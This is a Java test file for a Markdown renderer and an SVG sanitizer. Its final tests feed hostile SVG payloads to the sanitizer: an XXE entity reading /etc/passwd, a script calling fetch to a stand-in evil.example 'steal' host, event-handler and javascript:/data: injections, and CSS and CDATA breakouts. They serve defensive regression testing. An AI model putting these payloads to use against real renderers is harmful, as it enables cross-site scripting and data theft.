package com.thinkoff.tensorfold;

import java.util.List;

/**
 * JVM tests for Item 6 (Rendered answers): MarkdownParser (headings, nested lists, block quotes,
 * tables + RFC 4180 CSV export, display & inline math with currency guards, verified HTTPS links,
 * fenced code & SVG blocks, streaming incremental stability) and SvgSanitizer security defenses.
 */
public final class MarkdownRenderTest {
    private static void check(boolean cond, String msg) {
        if (!cond) throw new AssertionError(msg);
    }

    public static void main(String[] args) {
        testHeadingsListsQuotes();
        testTablesAndCsv();
        testMathAndCurrencyGuard();
        testLinksSecurity();
        testCodeAndSvgBlocks();
        testStreamingIncrementalStability();
        testSvgSanitizerSecurity();
        testSvgSanitizerHostileInputs();
        System.out.println("MarkdownRenderTest ok");
    }

    private static void testHeadingsListsQuotes() {
        String md = "# Main Title\n"
                + "## Subheading\n\n"
                + "- First bullet\n"
                + "  - Nested bullet\n"
                + "    - Deep nested\n"
                + "1. Numbered one\n"
                + "2. Numbered two\n\n"
                + "> Quoted wisdom line 1\n"
                + "> Quoted wisdom line 2\n";
        List<MarkdownParser.Block> blocks = MarkdownParser.parseBlocks(md, true);
        check(blocks.size() == 8, "expected 8 blocks, got " + blocks.size());
        check(blocks.get(0).kind == MarkdownParser.BlockKind.HEADING && blocks.get(0).level == 1
                && "Main Title".equals(blocks.get(0).text), "h1");
        check(blocks.get(1).kind == MarkdownParser.BlockKind.HEADING && blocks.get(1).level == 2
                && "Subheading".equals(blocks.get(1).text), "h2");
        check(blocks.get(2).kind == MarkdownParser.BlockKind.LIST_ITEM && !blocks.get(2).ordered
                && blocks.get(2).level == 0 && "First bullet".equals(blocks.get(2).text), "ul 0");
        check(blocks.get(3).kind == MarkdownParser.BlockKind.LIST_ITEM && blocks.get(3).level == 1, "ul nested 1");
        check(blocks.get(4).kind == MarkdownParser.BlockKind.LIST_ITEM && blocks.get(4).level == 2, "ul nested 2");
        check(blocks.get(5).kind == MarkdownParser.BlockKind.LIST_ITEM && blocks.get(5).ordered
                && "1.".equals(blocks.get(5).marker), "ol 1");
        check(blocks.get(6).kind == MarkdownParser.BlockKind.LIST_ITEM && blocks.get(6).ordered
                && "2.".equals(blocks.get(6).marker), "ol 2");
        check(blocks.get(7).kind == MarkdownParser.BlockKind.BLOCKQUOTE
                && blocks.get(7).text.contains("line 1\nQuoted wisdom line 2"), "blockquote");
    }

    private static void testTablesAndCsv() {
        String md = "| Model | Speed (tok/s) | Notes |\n"
                + "| :--- | ---: | --- |\n"
                + "| Qwen4 | 30.9 | Fast, \"twinplane\" |\n"
                + "| Baseline | 15.5 | Plain | extra |\n";
        List<MarkdownParser.Block> blocks = MarkdownParser.parseBlocks(md, true);
        check(blocks.size() == 1 && blocks.get(0).kind == MarkdownParser.BlockKind.TABLE, "table parsed");
        MarkdownParser.Block t = blocks.get(0);
        check(t.headers.size() == 3 && "Model".equals(t.headers.get(0)), "headers");
        check(t.rows.size() == 2, "2 data rows");
        check("Fast, \"twinplane\"".equals(t.rows.get(0).get(2)), "cell text");
        String csv = t.toCsv();
        check(csv.startsWith("Model,Speed (tok/s),Notes\n"), "csv header: " + csv);
        check(csv.contains("Qwen4,30.9,\"Fast, \"\"twinplane\"\"\""), "RFC 4180 CSV escaping: " + csv);
    }

    private static void testMathAndCurrencyGuard() {
        String md = "Display equation:\n\n$$\n\\int_0^1 x^2 \\, dx = \\frac{1}{3}\n$$\n\n"
                + "Also bracket math:\n\\[E = mc^2\\]\n\n"
                + "Inline math $x^2 + y^2 = z^2$ and \\(\\alpha + \\beta\\).\n\n"
                + "Currency: it costs $5 to $10, or $3.50 and $4.00 per cup.";
        List<MarkdownParser.Block> blocks = MarkdownParser.parseBlocks(md, true);
        boolean sawDollarDisplay = false, sawBracketDisplay = false;
        for (MarkdownParser.Block b : blocks) {
            if (b.kind == MarkdownParser.BlockKind.MATH_DISPLAY && b.text.contains("\\int_0^1")) sawDollarDisplay = true;
            if (b.kind == MarkdownParser.BlockKind.MATH_DISPLAY && b.text.equals("E = mc^2")) sawBracketDisplay = true;
        }
        check(sawDollarDisplay, "display $$ math parsed");
        check(sawBracketDisplay, "display \\[\\] math parsed");

        MarkdownParser.InlineResult mathLine = MarkdownParser.parseInline("Solve $x^2 + y^2 = z^2$ and \\(\\alpha\\).");
        check(mathLine.hasMath, "inline math detected");
        int mathRuns = 0;
        for (MarkdownParser.InlineRun r : mathLine.runs) {
            if (r.kind == MarkdownParser.InlineKind.MATH_INLINE) mathRuns++;
        }
        check(mathRuns == 2, "expected 2 inline math runs, got " + mathRuns);

        MarkdownParser.InlineResult money = MarkdownParser.parseInline("It costs $5 to $10, or $3.50 and $4.00.");
        check(!money.hasMath, "currency must NOT be misparsed as math!");
        check(money.text.equals("It costs $5 to $10, or $3.50 and $4.00."), "currency text preserved");

        // Snake_case identifiers must not turn into italic runs
        MarkdownParser.InlineResult snake = MarkdownParser.parseInline("Call foo_bar_baz and *real italic*");
        int italicCount = 0;
        for (MarkdownParser.InlineRun r : snake.runs) {
            if (r.kind == MarkdownParser.InlineKind.ITALIC) {
                italicCount++;
                check("real italic".equals(snake.text.substring(r.start, r.end)), "italic target");
            }
        }
        check(italicCount == 1 && snake.text.contains("foo_bar_baz"), "snake_case preserved");
    }

    private static void testLinksSecurity() {
        MarkdownParser.InlineResult ir = MarkdownParser.parseInline(
                "Safe [Docs](https://example.com/docs) vs [Evil](javascript:alert(1)) vs [Local](http://127.0.0.1/) vs [LAN](https://192.168.1.1/)");
        int linkCount = 0;
        for (MarkdownParser.InlineRun r : ir.runs) {
            if (r.kind == MarkdownParser.InlineKind.LINK) {
                linkCount++;
                check("https://example.com/docs".equals(r.target), "only public https link allowed: " + r.target);
            }
        }
        check(linkCount == 1, "expected 1 safe link, got " + linkCount);
        check(ir.text.contains("Evil") && ir.text.contains("Local"), "unsafe link labels kept as plain text");
    }

    private static void testCodeAndSvgBlocks() {
        String md = "```python\ndef hi():\n    return 42\n```\n\n"
                + "```svg\n<svg viewBox=\"0 0 100 50\"><rect width=\"100\" height=\"50\" fill=\"#f0f\"/></svg>\n```\n\n"
                + "<svg viewBox=\"0 0 20 20\"><circle cx=\"10\" cy=\"10\" r=\"8\"/></svg>";
        List<MarkdownParser.Block> blocks = MarkdownParser.parseBlocks(md, true);
        check(blocks.size() == 3, "expected 3 blocks, got " + blocks.size());
        check(blocks.get(0).kind == MarkdownParser.BlockKind.CODE_BLOCK && "python".equals(blocks.get(0).language), "python block");
        check(blocks.get(1).kind == MarkdownParser.BlockKind.SVG && blocks.get(1).text.contains("<rect"), "fenced svg block");
        check(blocks.get(2).kind == MarkdownParser.BlockKind.SVG && blocks.get(2).text.contains("<circle"), "bare svg block");
    }

    private static void testStreamingIncrementalStability() {
        String full = "# Heading\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\nFinal paragraph streaming here";
        String partial = "# Heading\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\nFinal para";
        List<MarkdownParser.Block> b1 = MarkdownParser.parseBlocks(partial, false);
        List<MarkdownParser.Block> b2 = MarkdownParser.parseBlocks(full, true);
        check(b1.size() == 3 && b2.size() == 3, "same 3 blocks");
        check(b1.get(0).closed && b1.get(0).signature().equals(b2.get(0).signature()), "heading block stable during streaming");
        check(b1.get(1).closed && b1.get(1).signature().equals(b2.get(1).signature()), "table block stable during streaming");
        check(!b1.get(2).closed && b2.get(2).closed, "trailing paragraph transitions from open to closed");
    }

    private static void testSvgSanitizerSecurity() {
        String evil = "<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
                + "<svg viewBox=\"0 0 200 100\" onload=\"alert(1)\">"
                + "<script>fetch('https://evil.example/steal')</script>"
                + "<foreignObject width=\"100\" height=\"100\"><body><img src=\"https://evil.example/p.png\"></body></foreignObject>"
                + "<style>@import url(https://evil.example/a.css); .a{fill:url(#g1);background:url(https://evil.example/x.png);}</style>"
                + "<defs><linearGradient id=\"g1\"><stop offset=\"0%\" stop-color=\"#fff\"/></linearGradient></defs>"
                + "<rect width=\"100\" height=\"50\" class=\"a\" onclick=\"evil()\" style=\"fill:url(#g1)\"/>"
                + "<use href=\"#g1\"/>"
                + "<use xlink:href=\"https://evil.example/bad.svg#x\"/>"
                + "<image href=\"https://evil.example/track.png\" width=\"10\" height=\"10\"/>"
                + "<animate attributeName=\"href\" to=\"javascript:alert(1)\"/>"
                + "<a href=\"javascript:alert(2)\"><text x=\"10\" y=\"20\">click</text></a>"
                + "</svg>";
        String clean = SvgSanitizer.sanitize(evil);
        check(clean != null, "sanitizer dropped valid root svg");
        check(clean.contains("xmlns=\"http://www.w3.org/2000/svg\""), "xmlns added");
        check(clean.contains("<rect") && clean.contains("url(#g1)") && clean.contains("href=\"#g1\""),
                "safe shapes & local #id refs kept: " + clean);
        check(!clean.toLowerCase().contains("script"), "script leaked: " + clean);
        check(!clean.toLowerCase().contains("foreignobject"), "foreignObject leaked: " + clean);
        check(!clean.toLowerCase().contains("onload"), "onload leaked: " + clean);
        check(!clean.toLowerCase().contains("onclick"), "onclick leaked: " + clean);
        check(!clean.toLowerCase().contains("evil.example"), "external URL leaked: " + clean);
        check(!clean.toLowerCase().contains("javascript:"), "javascript: leaked: " + clean);
        check(!clean.toLowerCase().contains("doctype") && !clean.toLowerCase().contains("entity"), "DOCTYPE/ENTITY leaked");
        check(!clean.toLowerCase().contains("<image"), "image element leaked");
        check(!clean.toLowerCase().contains("<animate"), "dangerous animate leaked");
        check(SvgSanitizer.sanitize("not an svg") == null, "non-svg rejected");

        // Regression tests for adversarial SVG breakouts & CSS escapes
        String cdataBreakout = "<svg><style><![CDATA[</style><script>alert(1)</script><foreignObject><h1>pwn</h1></foreignObject>]]></style><rect width=\"10\" height=\"10\"/></svg>";
        String cleanCdata = SvgSanitizer.sanitize(cdataBreakout);
        check(cleanCdata != null && !cleanCdata.toLowerCase().contains("<script")
                && !cleanCdata.toLowerCase().contains("foreignobject"), "CDATA style breakout blocked: " + cleanCdata);

        String cssEscape = "<svg><style>@\\69mport \"https://evil.example/a.css\"; .x{fill:\\75rl(https://evil.example/p.png);background:image-set(\"https://evil.example/b.png\" 1x);}</style><rect width=\"5\" height=\"5\"/></svg>";
        String cleanCss = SvgSanitizer.sanitize(cssEscape);
        check(cleanCss != null && !cleanCss.contains("evil.example") && !cleanCss.toLowerCase().contains("import")
                && !cleanCss.toLowerCase().contains("image-set"), "CSS escape & image-set blocked: " + cleanCss);

        String htmlBreakout = "<svg><img src=\"https://evil.example/x\"/><div onclick=\"x\">hi</div><animateColor attributeName=\"fill\" to=\"red\"/><circle cx=\"5\" cy=\"5\" r=\"4\"/></svg>";
        String cleanHtml = SvgSanitizer.sanitize(htmlBreakout);
        check(cleanHtml != null && !cleanHtml.toLowerCase().contains("<img") && !cleanHtml.toLowerCase().contains("<div")
                && !cleanHtml.toLowerCase().contains("animatecolor") && cleanHtml.contains("<circle"), "HTML5 & animateColor blocked: " + cleanHtml);

        // Size cap enforcement
        StringBuilder huge = new StringBuilder("<svg>");
        for (int i = 0; i < 15000; i++) huge.append("<rect width=\"1\" height=\"1\"/>");
        huge.append("</svg>");
        check(SvgSanitizer.sanitize(huge.toString()) == null, "oversized SVG rejected");

        // Parser edge cases: narrow GFM table, Wikipedia parens link, inline SVG, 4-backtick fence, trailing math text
        List<MarkdownParser.Block> narrow = MarkdownParser.parseBlocks("| # | Name |\n| - | -- |\n| 1 | Ada |", true);
        check(narrow.size() == 1 && narrow.get(0).kind == MarkdownParser.BlockKind.TABLE, "narrow GFM table parsed");

        MarkdownParser.InlineResult wikiLink = MarkdownParser.parseInline("[Java](https://en.wikipedia.org/wiki/Java_(programming_language))");
        check(wikiLink.runs.size() == 1
                && "https://en.wikipedia.org/wiki/Java_(programming_language)".equals(wikiLink.runs.get(0).target),
                "balanced parens link: " + (wikiLink.runs.isEmpty() ? "none" : wikiLink.runs.get(0).target));

        List<MarkdownParser.Block> inlineSvg = MarkdownParser.parseBlocks("Here is a chart: <svg viewBox=\"0 0 10 10\"><svg><rect/></svg></svg> done.", true);
        check(inlineSvg.size() == 3 && inlineSvg.get(1).kind == MarkdownParser.BlockKind.SVG
                && inlineSvg.get(2).text.equals("done."), "inline nested svg + trailing prose: " + inlineSvg.size());

        List<MarkdownParser.Block> fence4 = MarkdownParser.parseBlocks("````md\n```python\nx = 1\n```\n````", true);
        check(fence4.size() == 1 && fence4.get(0).kind == MarkdownParser.BlockKind.CODE_BLOCK
                && fence4.get(0).text.contains("```python"), "4-backtick fence preserves inner triple backticks");

        List<MarkdownParser.Block> mathTrail = MarkdownParser.parseBlocks("$$E=mc^2$$ where c is speed of light.", true);
        check(mathTrail.size() == 2 && mathTrail.get(0).kind == MarkdownParser.BlockKind.MATH_DISPLAY
                && mathTrail.get(1).text.contains("speed of light"), "trailing text after $$ preserved");
    }

    /** Hostile-input regression suite for SvgSanitizer (entities, @font-face, feImage, tag breakouts, unclosed tags). */
    private static void testSvgSanitizerHostileInputs() {
        // 1. script + on* event handlers (mixed case, unquoted, single/double quoted)
        String scriptOn = "<svg ONLOAD=alert(1)><ScRiPt>alert(2)</ScRiPt><rect width='10' height='10' onMouseOver=\"alert(3)\" onfocus='alert(4)'/></svg>";
        String c1 = SvgSanitizer.sanitize(scriptOn);
        check(c1 != null && !c1.toLowerCase().contains("script") && !c1.toLowerCase().contains("onload")
                && !c1.toLowerCase().contains("onmouseover") && !c1.toLowerCase().contains("onfocus"),
                "script/on* stripped: " + c1);

        // 2. javascript: and data: hrefs (plain, whitespace-padded, entity-encoded)
        String badHrefs = "<svg>"
                + "<use href=\"javascript:alert(1)\"/>"
                + "<use xlink:href=\"data:image/svg+xml,<svg onload=alert(1)>\"/>"
                + "<use href=\"&#x6a;avascript:alert(2)\"/>"
                + "<use href=\"&#100;ata:text/html,<script>alert(3)</script>\"/>"
                + "<rect fill=\"&#x6a;avascript:alert(4)\" width=\"10\" height=\"10\"/>"
                + "</svg>";
        String c2 = SvgSanitizer.sanitize(badHrefs);
        check(c2 != null && !c2.toLowerCase().contains("javascript:") && !c2.toLowerCase().contains("data:")
                && !c2.contains("href="), "javascript:/data: hrefs blocked: " + c2);

        // 3. External url() in presentation attributes, style="", <style>, @font-face, and entity-encoded &#x75;rl
        String extUrls = "<svg>"
                + "<style>@font-face{font-family:x;src:url(https://evil.example/f.woff2);} .a{fill:url(https://evil.example/g.svg#a);}</style>"
                + "<rect fill=\"url(https://evil.example/bg.svg#p)\" clip-path=\"url(//evil.example/c)\" width=\"10\" height=\"10\"/>"
                + "<rect fill=\"&#x75;rl(https://evil.example/hex.svg#p)\" style=\"background:&#117;rl(https://evil.example/dec.png)\" width=\"5\" height=\"5\"/>"
                + "</svg>";
        String c3 = SvgSanitizer.sanitize(extUrls);
        check(c3 != null && !c3.toLowerCase().contains("evil.example") && !c3.toLowerCase().contains("font-face"),
                "external url(), @font-face, and &#x75;rl blocked: " + c3);

        // 4. <feImage> (self-closing and subtree)
        String feImg = "<svg><defs><filter id=\"f\"><feImage href=\"https://evil.example/x.png\"/><feImage xlink:href=\"#ok\"><animate attributeName=\"href\" to=\"https://evil.example/y.png\"/></feImage></filter></defs><rect filter=\"url(#f)\" width=\"10\" height=\"10\"/></svg>";
        String c4 = SvgSanitizer.sanitize(feImg);
        check(c4 != null && !c4.toLowerCase().contains("feimage") && !c4.toLowerCase().contains("evil.example")
                && c4.contains("filter=\"url(#f)\""), "feImage stripped while preserving local #f filter: " + c4);

        // 5. </title>, </desc>, </textarea> HTML5 breakout attempts
        String breakouts = "<svg>"
                + "<title>safe<img src=x onerror=alert(1)></title></title><script>alert(1)</script>"
                + "<desc>info<![CDATA[</desc><iframe src=https://evil.example>]]></desc>"
                + "<textarea></textarea><img src=https://evil.example/t.png/></textarea>"
                + "<circle cx=\"5\" cy=\"5\" r=\"3\"/>"
                + "</svg>";
        String c5 = SvgSanitizer.sanitize(breakouts);
        check(c5 != null && !c5.toLowerCase().contains("<script") && !c5.toLowerCase().contains("<img")
                && !c5.toLowerCase().contains("<iframe") && !c5.toLowerCase().contains("textarea")
                && !c5.toLowerCase().contains("evil.example") && c5.contains("<circle"),
                "title/desc/textarea breakouts neutralized: " + c5);
        // Verify no unmatched closing </title> was emitted
        check(c5.indexOf("</title>") == c5.lastIndexOf("</title>"), "no stray </title>: " + c5);

        // 6. Unclosed tags & truncated payloads
        check(SvgSanitizer.sanitize("<svg><rect width=\"10\"") == null, "truncated svg without </svg> rejected");
        String unclosedScript = SvgSanitizer.sanitize("<svg><rect width=\"10\" height=\"10\"/><script>alert(1)</svg>");
        check(unclosedScript != null && !unclosedScript.toLowerCase().contains("script")
                && !unclosedScript.contains("alert") && unclosedScript.endsWith("</svg>"),
                "unclosed <script> closed safely: " + unclosedScript);
        String unclosedGroup = SvgSanitizer.sanitize("<svg><g><rect width=\"10\" height=\"10\"></svg>");
        check(unclosedGroup != null && unclosedGroup.contains("</rect></g></svg>"),
                "unclosed inner tags balanced cleanly: " + unclosedGroup);
        String unclosedStyle = SvgSanitizer.sanitize("<svg><style>.a{fill:url(https://evil.example/x);color:red}</svg>");
        check(unclosedStyle != null && !unclosedStyle.contains("evil.example")
                && unclosedStyle.endsWith("</style></svg>"),
                "unclosed <style> sanitized and closed: " + unclosedStyle);
    }
}
